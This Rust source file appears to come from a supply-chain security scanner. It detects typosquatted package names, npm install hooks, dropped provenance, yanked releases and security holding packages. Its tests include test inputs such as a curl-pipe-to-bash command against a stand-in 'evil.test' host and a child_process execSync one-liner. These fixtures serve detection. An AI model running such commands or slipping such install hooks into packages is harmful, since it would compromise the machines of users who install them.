        Ecosystem::PyPi => extract_pypi_metadata(body, version),
        Ecosystem::CratesIo => extract_crates_io_metadata(body, version),
        Ecosystem::Go | Ecosystem::GitHubActions => PackageMetadata::default(),
    }
}

fn extract_npm_metadata(body: &Value, version: &str) -> PackageMetadata {
    let mut meta = PackageMetadata {
        created_at: parse_npm_created_at(body),
        ..PackageMetadata::default()
    };

    let time_map = body.get("time").and_then(Value::as_object);
    let versions_map = body.get("versions").and_then(Value::as_object);
    let latest_tag = body
        .pointer("/dist-tags/latest")
        .and_then(Value::as_str)
        .map(str::to_string);

    if !version.is_empty() {
        meta.version_published_at = time_map
            .and_then(|t| t.get(version))
            .and_then(Value::as_str)
            .and_then(parse_timestamp);
    }

    // Security holding package detection (`0.0.1-security` / "security holding package").
    let top_desc = body
        .get("description")
        .and_then(Value::as_str)
        .unwrap_or_default();
    let ver_obj = (!version.is_empty())
        .then(|| versions_map.and_then(|vm| vm.get(version)))
        .flatten();
    let ver_desc = ver_obj
        .and_then(|v| v.get("description"))
        .and_then(Value::as_str)
        .unwrap_or_default();
    let has_holding_version =
        versions_map.is_some_and(|vm| vm.contains_key("0.0.1-security") && vm.len() == 1);

    if version == "0.0.1-security" {
        meta.security_holding = Some(SecurityHoldingInfo {
            reason: "pinned version is npm's `0.0.1-security` holding stub".to_string(),
            latest_tag: latest_tag.clone(),
        });
    } else if latest_tag.as_deref() == Some("0.0.1-security") {
        meta.security_holding = Some(SecurityHoldingInfo {
            reason: "npm `dist-tags.latest` is `0.0.1-security`".to_string(),
            latest_tag: latest_tag.clone(),
        });
    } else if has_holding_version {
        meta.security_holding = Some(SecurityHoldingInfo {
            reason: "only published npm version is `0.0.1-security`".to_string(),
            latest_tag: latest_tag.clone(),
        });
    } else if top_desc
        .to_ascii_lowercase()
        .contains("security holding package")
        || ver_desc
            .to_ascii_lowercase()
            .contains("security holding package")
    {
        meta.security_holding = Some(SecurityHoldingInfo {
            reason: "npm package description identifies a security holding package".to_string(),
            latest_tag: latest_tag.clone(),
        });
    }

    if let Some(target_ver) = ver_obj {
        meta.npm_install_scripts = extract_npm_install_scripts(target_ver);

        // Compare against chronologically earlier versions in `time` + `versions`.
        if let (Some(target_ts), Some(tmap), Some(vmap)) =
            (meta.version_published_at, time_map, versions_map)
        {
            let mut earlier: Vec<(Timestamp, &str, &Value)> = vmap
                .iter()
                .filter(|(k, _)| k.as_str() != version)
                .filter_map(|(k, v)| {
                    let ts = tmap
                        .get(k)
                        .and_then(Value::as_str)
                        .and_then(parse_timestamp)?;
                    (ts < target_ts).then_some((ts, k.as_str(), v))
                })
                .collect();
            // Sort newest-first so index 0 is the immediately preceding release.
            earlier.sort_by(|a, b| b.0.cmp(&a.0).then_with(|| a.1.cmp(b.1)));

            if let Some((_, prev_name, prev_obj)) = earlier.first() {
                meta.npm_prev_version = Some((*prev_name).to_string());
                meta.npm_prev_had_install_script =
                    Some(!extract_npm_install_scripts(prev_obj).is_empty());
            }

            if !npm_version_has_provenance(target_ver)
                && let Some((_, attested_ver, _)) = earlier
                    .iter()
                    .take(3)
                    .find(|(_, _, obj)| npm_version_has_provenance(obj))
            {
                meta.npm_provenance_dropped_from = Some((*attested_ver).to_string());
            }
        }
    }

    meta
}

fn extract_npm_install_scripts(ver_obj: &Value) -> Vec<(String, String)> {
    let Some(scripts) = ver_obj.get("scripts").and_then(Value::as_object) else {
        return Vec::new();
    };
    let mut hooks = Vec::new();
    for hook in NPM_INSTALL_HOOKS {
        if let Some(cmd) = scripts.get(*hook).and_then(Value::as_str) {
            let trimmed = cmd.trim();
            if !trimmed.is_empty() {
                hooks.push(((*hook).to_string(), trimmed.to_string()));
            }
        }
    }
    hooks
}

fn npm_version_has_provenance(ver_obj: &Value) -> bool {
    ver_obj
        .pointer("/dist/attestations")
        .and_then(Value::as_object)
        .is_some_and(|obj| !obj.is_empty())
}

fn extract_pypi_metadata(body: &Value, version: &str) -> PackageMetadata {
    let mut meta = PackageMetadata {
        created_at: parse_pypi_created_at(body),
        ..PackageMetadata::default()
    };

    if version.is_empty() {
        return meta;
    }

    if let Some(files) = body
        .get("releases")
        .and_then(Value::as_object)
        .and_then(|r| r.get(version))
        .and_then(Value::as_array)
        && !files.is_empty()
    {
        let mut earliest: Option<Timestamp> = None;
        let mut all_yanked = true;
        let mut yanked_reason: Option<String> = None;

        for file in files {
            if let Some(ts) = parse_pypi_file_timestamp(file) {
                earliest = Some(match earliest {
                    Some(curr) => curr.min(ts),
                    None => ts,
                });
            }
            if file.get("yanked").and_then(Value::as_bool) != Some(true) {
                all_yanked = false;
            } else if yanked_reason.is_none() {
                yanked_reason = file
                    .get("yanked_reason")
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(str::to_string);
            }
        }

        meta.version_published_at = earliest;
        if all_yanked {
            meta.yanked = Some(YankedInfo {
                reason: yanked_reason,
            });
        }
    }

    if meta.yanked.is_none()
        && body.pointer("/info/version").and_then(Value::as_str) == Some(version)
        && body.pointer("/info/yanked").and_then(Value::as_bool) == Some(true)
    {
        let reason = body
            .pointer("/info/yanked_reason")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string);
        meta.yanked = Some(YankedInfo { reason });
    }

    meta
}

fn extract_crates_io_metadata(body: &Value, version: &str) -> PackageMetadata {
    let mut meta = PackageMetadata {
        created_at: parse_crates_io_created_at(body),
        ..PackageMetadata::default()
    };

    if version.is_empty() {
        return meta;
    }

    if let Some(versions) = body.get("versions").and_then(Value::as_array)
        && let Some(ver) = versions
            .iter()
            .find(|v| v.get("num").and_then(Value::as_str) == Some(version))
    {
        meta.version_published_at = ver
            .get("created_at")
            .and_then(Value::as_str)
            .and_then(parse_timestamp);

        if ver.get("yanked").and_then(Value::as_bool) == Some(true) {
            let reason = ver
                .get("yank_message")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            meta.yanked = Some(YankedInfo { reason });
        }
    }

    meta
}

fn parse_npm_created_at(body: &Value) -> Option<Timestamp> {
    let time = body.get("time")?.as_object()?;
    if let Some(created) = time.get("created").and_then(Value::as_str)
        && let Some(ts) = parse_timestamp(created)
    {
        return Some(ts);
    }

    time.iter()
        .filter(|(k, _)| k.as_str() != "modified")
        .filter_map(|(_, v)| v.as_str().and_then(parse_timestamp))
        .min()
}

fn parse_pypi_file_timestamp(file: &Value) -> Option<Timestamp> {
    file.get("upload_time_iso_8601")
        .and_then(Value::as_str)
        .and_then(parse_timestamp)
        .or_else(|| {
            file.get("upload_time")
                .and_then(Value::as_str)
                .and_then(parse_timestamp)
        })
}

fn parse_pypi_created_at(body: &Value) -> Option<Timestamp> {
    let releases = body.get("releases")?.as_object()?;
    let mut earliest: Option<Timestamp> = None;

    for files in releases.values() {
        let Some(arr) = files.as_array() else {
            continue;
        };
        for file in arr {
            if let Some(t) = parse_pypi_file_timestamp(file) {
                earliest = Some(match earliest {
                    Some(curr) => curr.min(t),
                    None => t,
                });
            }
        }
    }

    earliest
}

fn parse_crates_io_created_at(body: &Value) -> Option<Timestamp> {
    body.pointer("/crate/created_at")
        .and_then(Value::as_str)
        .and_then(parse_timestamp)
}

fn parse_timestamp(raw: &str) -> Option<Timestamp> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Ok(ts) = trimmed.parse::<Timestamp>() {
        return Some(ts);
    }
    // PyPI's legacy `upload_time` omits the trailing `Z`.
    if !trimmed.ends_with('Z') && !trimmed.contains('+') {
        let with_z = format!("{trimmed}Z");
        if let Ok(ts) = with_z.parse::<Timestamp>() {
            return Some(ts);
        }
    }
    None
}

fn popular_packages_for(ecosystem: Ecosystem) -> &'static [&'static str] {
    match ecosystem {
        Ecosystem::Npm => POPULAR_NPM_PACKAGES,
        Ecosystem::PyPi => POPULAR_PYPI_PACKAGES,
        Ecosystem::CratesIo => POPULAR_CRATES_PACKAGES,
        Ecosystem::Go | Ecosystem::GitHubActions => &[],
    }
}

fn strip_separators(name: &str) -> String {
    name.chars()
        .filter(|c| !matches!(c, '-' | '_' | '.'))
        .collect()
}

fn detect_typosquat(ecosystem: Ecosystem, raw_name: &str) -> Option<TyposquatMatch> {
    let popular = popular_packages_for(ecosystem);
    if popular.is_empty() {
        return None;
    }

    let cand_norm = normalize_package_name(ecosystem, raw_name).to_ascii_lowercase();
    if cand_norm.len() < 5 {
        return None;
    }
    // DefinitelyTyped npm declarations (`@types/*`) are legitimate companion packages.
    if ecosystem == Ecosystem::Npm && cand_norm.starts_with("@types/") {
        return None;
    }

    // Exact match against any known popular package is never a typosquat.
    if popular
        .iter()
        .any(|p| normalize_package_name(ecosystem, p).to_ascii_lowercase() == cand_norm)
    {
        return None;
    }

    let cand_scoped = cand_norm.starts_with('@');
    let cand_stripped = strip_separators(&cand_norm);

    // 1. Check separator omission/swap (e.g. `crossenv` vs `cross-env`, `serdejson` vs `serde-json`)
    //    and npm scope flattening (e.g. `anthropic-ai-sdk` vs `@anthropic-ai/sdk`).
    for &target in popular {
        let pop_norm = normalize_package_name(ecosystem, target).to_ascii_lowercase();
        let pop_scoped = pop_norm.starts_with('@');

        if !cand_scoped && !pop_scoped {
            let pop_stripped = strip_separators(&pop_norm);
            if pop_stripped.len() >= 5 && cand_stripped == pop_stripped && cand_norm != pop_norm {
                return Some(TyposquatMatch {
                    target,
                    technique: "separator-omission-or-swap",
                    distance: damerau_levenshtein(&cand_norm, &pop_norm),
                });
            }
        } else if ecosystem == Ecosystem::Npm && !cand_scoped && pop_scoped {
            let flattened = pop_norm.trim_start_matches('@').replace('/', "-");
            if flattened.len() >= 10
                && (cand_norm == flattened || cand_stripped == strip_separators(&flattened))
            {
                return Some(TyposquatMatch {
                    target,
                    technique: "scope-confusion",
                    distance: damerau_levenshtein(&cand_norm, &pop_norm),
                });
            }
        }
    }

    // 2. Check Damerau-Levenshtein distance == 1 (single substitution, insertion, deletion,
    //    or adjacent transposition) for names of length >= 5.
    for &target in popular {
        let pop_norm = normalize_package_name(ecosystem, target).to_ascii_lowercase();
        if pop_norm.len() < 5 {
            continue;
        }
        // Only compare scoped npm packages against scoped targets to avoid false positives.
        if cand_scoped != pop_norm.starts_with('@') {
            continue;
        }
        if cand_norm.len().abs_diff(pop_norm.len()) > 1 {
            continue;
        }
        if damerau_levenshtein(&cand_norm, &pop_norm) == 1 {
            return Some(TyposquatMatch {
                target,
                technique: "single-edit-or-transposition",
                distance: 1,
            });
        }
    }

    None
}

/// Optimal String Alignment (restricted Damerau-Levenshtein) distance over characters.
fn damerau_levenshtein(a: &str, b: &str) -> usize {
    let a_chars: Vec<char> = a.chars().collect();
    let b_chars: Vec<char> = b.chars().collect();
    let n = a_chars.len();
    let m = b_chars.len();

    if n == 0 {
        return m;
    }
    if m == 0 {
        return n;
    }

    let mut dp = vec![vec![0usize; m + 1]; n + 1];
    for (i, row) in dp.iter_mut().enumerate() {
        row[0] = i;
    }
    for (j, cell) in dp[0].iter_mut().enumerate() {
        *cell = j;
    }

    for i in 1..=n {
        for j in 1..=m {
            let cost = usize::from(a_chars[i - 1] != b_chars[j - 1]);
            let mut best = (dp[i - 1][j] + 1)
                .min(dp[i][j - 1] + 1)
                .min(dp[i - 1][j - 1] + cost);
            if i > 1
                && j > 1
                && a_chars[i - 1] == b_chars[j - 2]
                && a_chars[i - 2] == b_chars[j - 1]
            {
                best = best.min(dp[i - 2][j - 2] + 1);
            }
            dp[i][j] = best;
        }
    }

    dp[n][m]
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_comp(ecosystem: Ecosystem, name: &str, version: &str) -> Component {
        Component {
            ecosystem,
            name: name.to_string(),
            version: version.to_string(),
            commit: None,
            path: "lockfile".to_string(),
            line: Some(1),
        }
    }

    #[test]
    fn extracts_created_timestamps_from_npm_pypi_and_crates_io() {
        let npm = json!({
            "name": "@scope/pkg",
            "time": {
                "created": "2026-12-01T12:00:00.000Z",
                "modified": "2026-12-03T12:00:00.000Z",
                "0.1.0": "2026-12-01T12:00:00.000Z"
            }
        });
        assert_eq!(
            parse_npm_created_at(&npm).unwrap().to_string(),
            "2026-12-01T12:00:00Z"
        );

        let pypi = json!({
            "releases": {
                "0.2.0": [{ "upload_time_iso_8601": "2026-12-03T09:00:00Z" }],
                "0.1.0": [{ "upload_time": "2026-12-01T08:30:00" }]
            }
        });
        assert_eq!(
            parse_pypi_created_at(&pypi).unwrap().to_string(),
            "2026-12-01T08:30:00Z"
        );

        let crates = json!({
            "crate": {
                "name": "brand-new-crate",
                "created_at": "2026-12-02T15:45:00.123456+00:00"
            }
        });
        assert_eq!(
            parse_crates_io_created_at(&crates).unwrap().to_string(),
            "2026-12-02T15:45:00.123456Z"
        );
    }

    #[test]
    fn normalizes_package_names_per_ecosystem() {
        assert_eq!(
            normalize_package_name(Ecosystem::PyPi, "My_Cool.Pkg"),
            "my-cool-pkg"
        );
        assert_eq!(
            normalize_package_name(Ecosystem::CratesIo, "serde_json"),
            "serde-json"
        );
        assert_eq!(
            normalize_package_name(Ecosystem::Npm, "@scope/pkg"),
            "@scope/pkg"
        );
    }

    #[test]
    fn extracts_npm_version_age_scripts_provenance_drop_and_security_holding() {
        let npm = json!({
            "name": "hijacked-lib",
            "time": {
                "created": "2021-01-01T00:00:00.000Z",
                "1.0.0": "2026-11-01T00:00:00.000Z",
                "1.0.1": "2026-12-10T10:00:00.000Z"
            },
            "dist-tags": { "latest": "1.0.1" },
            "versions": {
                "1.0.0": {
                    "dist": {
                        "attestations": {
                            "url": "https://registry.npmjs.org/-/npm/v1/attestations/hijacked-lib@1.0.0",
                            "provenance": { "predicateType": "https://slsa.dev/provenance/v1" }
                        }
                    }
                },
                "1.0.1": {
                    "scripts": {
                        "postinstall": "node ./setup.js"
                    },
                    "dist": {}
                }
            }
        });

        let meta = extract_npm_metadata(&npm, "1.0.1");
        assert_eq!(
            meta.version_published_at.unwrap().to_string(),
            "2026-12-10T10:00:00Z"
        );
        assert_eq!(meta.npm_provenance_dropped_from.as_deref(), Some("1.0.0"));
        assert_eq!(meta.npm_prev_had_install_script, Some(false));
        assert_eq!(meta.npm_prev_version.as_deref(), Some("1.0.0"));
        assert_eq!(meta.npm_install_scripts.len(), 1);
        assert!(meta.security_holding.is_none());

        let holding = json!({
            "name": "evil-taken-down",
            "description": "security holding package",
            "dist-tags": { "latest": "0.0.1-security" },
            "versions": {
                "0.0.1-security": { "version": "0.0.1-security" }
            }
        });
        let h_meta = extract_npm_metadata(&holding, "1.2.3");
        assert!(h_meta.security_holding.is_some());
    }

    #[test]
    fn extracts_pypi_and_crates_io_yanked_and_version_age() {
        let pypi = json!({
            "releases": {
                "1.0.0": [{ "upload_time_iso_8601": "2024-01-01T00:00:00Z", "yanked": false }],
                "1.0.1": [{
                    "upload_time_iso_8601": "2026-12-10T09:00:00Z",
                    "yanked": true,
                    "yanked_reason": "Compromised release containing malware"
                }]
            }
        });
        let p_meta = extract_pypi_metadata(&pypi, "1.0.1");
        assert_eq!(
            p_meta.version_published_at.unwrap().to_string(),
            "2026-12-10T09:00:00Z"
        );
        let p_yank = p_meta.yanked.expect("yanked");
        assert_eq!(
            classify_yank_severity(p_yank.reason.as_deref()),
            (Severity::Critical, vec![Urgency::Malware])
        );

        let crates = json!({
            "crate": { "name": "demo", "created_at": "2022-01-01T00:00:00Z" },
            "versions": [
                {
                    "num": "2.1.0",
                    "created_at": "2026-12-10T08:00:00Z",
                    "yanked": true,
                    "yank_message": "RUSTSEC-2026-0001 security vulnerability"
                }
            ]
        });
        let c_meta = extract_crates_io_metadata(&crates, "2.1.0");
        assert_eq!(
            c_meta.version_published_at.unwrap().to_string(),
            "2026-12-10T08:00:00Z"
        );
        let c_yank = c_meta.yanked.expect("yanked");
        assert_eq!(
            classify_yank_severity(c_yank.reason.as_deref()),
            (Severity::High, Vec::new())
        );
    }

    #[test]
    fn classifies_npm_install_scripts_without_flagging_benign_mature_upgrades() {
        assert_eq!(
            classify_npm_install_script("curl -sSL https://evil.test/p.sh | bash"),
            ScriptDanger::Critical
        );
        assert_eq!(
            classify_npm_install_script("node -e \"require('child_process').execSync('id')\""),
            ScriptDanger::High
        );
        assert_eq!(
            classify_npm_install_script("node install.js"),
            ScriptDanger::Standard
        );

        // Mature package whose previous version also ran `node install.js` should NOT fire.
        let comp = mk_comp(Ecosystem::Npm, "esbuild", "0.24.1");
        let benign_meta = PackageMetadata {
            npm_install_scripts: vec![("postinstall".to_string(), "node install.js".to_string())],
            npm_prev_had_install_script: Some(true),
            npm_prev_version: Some("0.24.0".to_string()),
            ..PackageMetadata::default()
        };
        assert!(
            evaluate_npm_install_scripts(&comp, &benign_meta, false, false, "https://r").is_none()
        );

        // Same script newly introduced on an upgrade MUST fire at High.
        let introduced_meta = PackageMetadata {
            npm_prev_had_install_script: Some(false),
            ..benign_meta
        };
        let finding =
            evaluate_npm_install_scripts(&comp, &introduced_meta, false, false, "https://r")
                .expect("should flag newly introduced hook");
        assert_eq!(finding.severity, Severity::High);
        assert_eq!(finding.rule_id, "supply-chain/npm-install-script");
    }

    #[test]
    fn detects_typosquats_and_avoids_legit_exact_or_short_matches() {
        let added = vec![
            mk_comp(Ecosystem::PyPi, "reqeusts", "2.31.0"),
            mk_comp(Ecosystem::Npm, "crossenv", "1.0.0"),
            mk_comp(Ecosystem::Npm, "anthropic-ai-sdk", "0.1.0"),
            mk_comp(Ecosystem::Npm, "@anthropic-ai/skd", "0.1.0"),
            mk_comp(Ecosystem::CratesIo, "sered", "1.0.0"),
            mk_comp(Ecosystem::CratesIo, "serdejson", "1.0.0"),
            // Legit exact / companion / short / unrelated names must NOT fire:
            mk_comp(Ecosystem::PyPi, "requests", "2.32.0"),
            mk_comp(Ecosystem::CratesIo, "serde_json", "1.0.140"),
            mk_comp(Ecosystem::Npm, "@types/lodash", "4.17.0"),
            mk_comp(Ecosystem::Npm, "lodash", "4.17.21"),
            mk_comp(Ecosystem::Npm, "my-totally-custom-pkg", "1.0.0"),
            mk_comp(Ecosystem::CratesIo, "mime", "0.3.17"),
        ];

        let findings = check_typosquatting(&added);
        let flagged: Vec<(&str, &str)> = findings
            .iter()
            .map(|f| {
                assert_eq!(f.rule_id, "supply-chain/typosquat-package");
                assert_eq!(f.severity, Severity::High);
                (
                    f.details.as_ref().unwrap()["package"].as_str().unwrap(),
                    f.details.as_ref().unwrap()["similar_to"].as_str().unwrap(),
                )
            })
            .collect();

        assert_eq!(
            flagged,
            vec![
                ("reqeusts", "requests"),
                ("crossenv", "cross-env"),
                ("anthropic-ai-sdk", "@anthropic-ai/sdk"),
                ("@anthropic-ai/skd", "@anthropic-ai/sdk"),
                ("sered", "serde"),
                ("serdejson", "serde-json"),
            ]
        );
    }

    #[test]
    fn popular_lists_have_no_internal_false_positives() {
        for &pkg in POPULAR_NPM_PACKAGES {
            assert!(
                detect_typosquat(Ecosystem::Npm, pkg).is_none(),
                "npm popular package {pkg} should not self-flag"
            );
        }
        for &pkg in POPULAR_PYPI_PACKAGES {
            assert!(
                detect_typosquat(Ecosystem::PyPi, pkg).is_none(),
                "PyPI popular package {pkg} should not self-flag"
            );
        }
        for &pkg in POPULAR_CRATES_PACKAGES {
            assert!(
                detect_typosquat(Ecosystem::CratesIo, pkg).is_none(),
                "crates.io popular package {pkg} should not self-flag"
            );
        }
    }
}
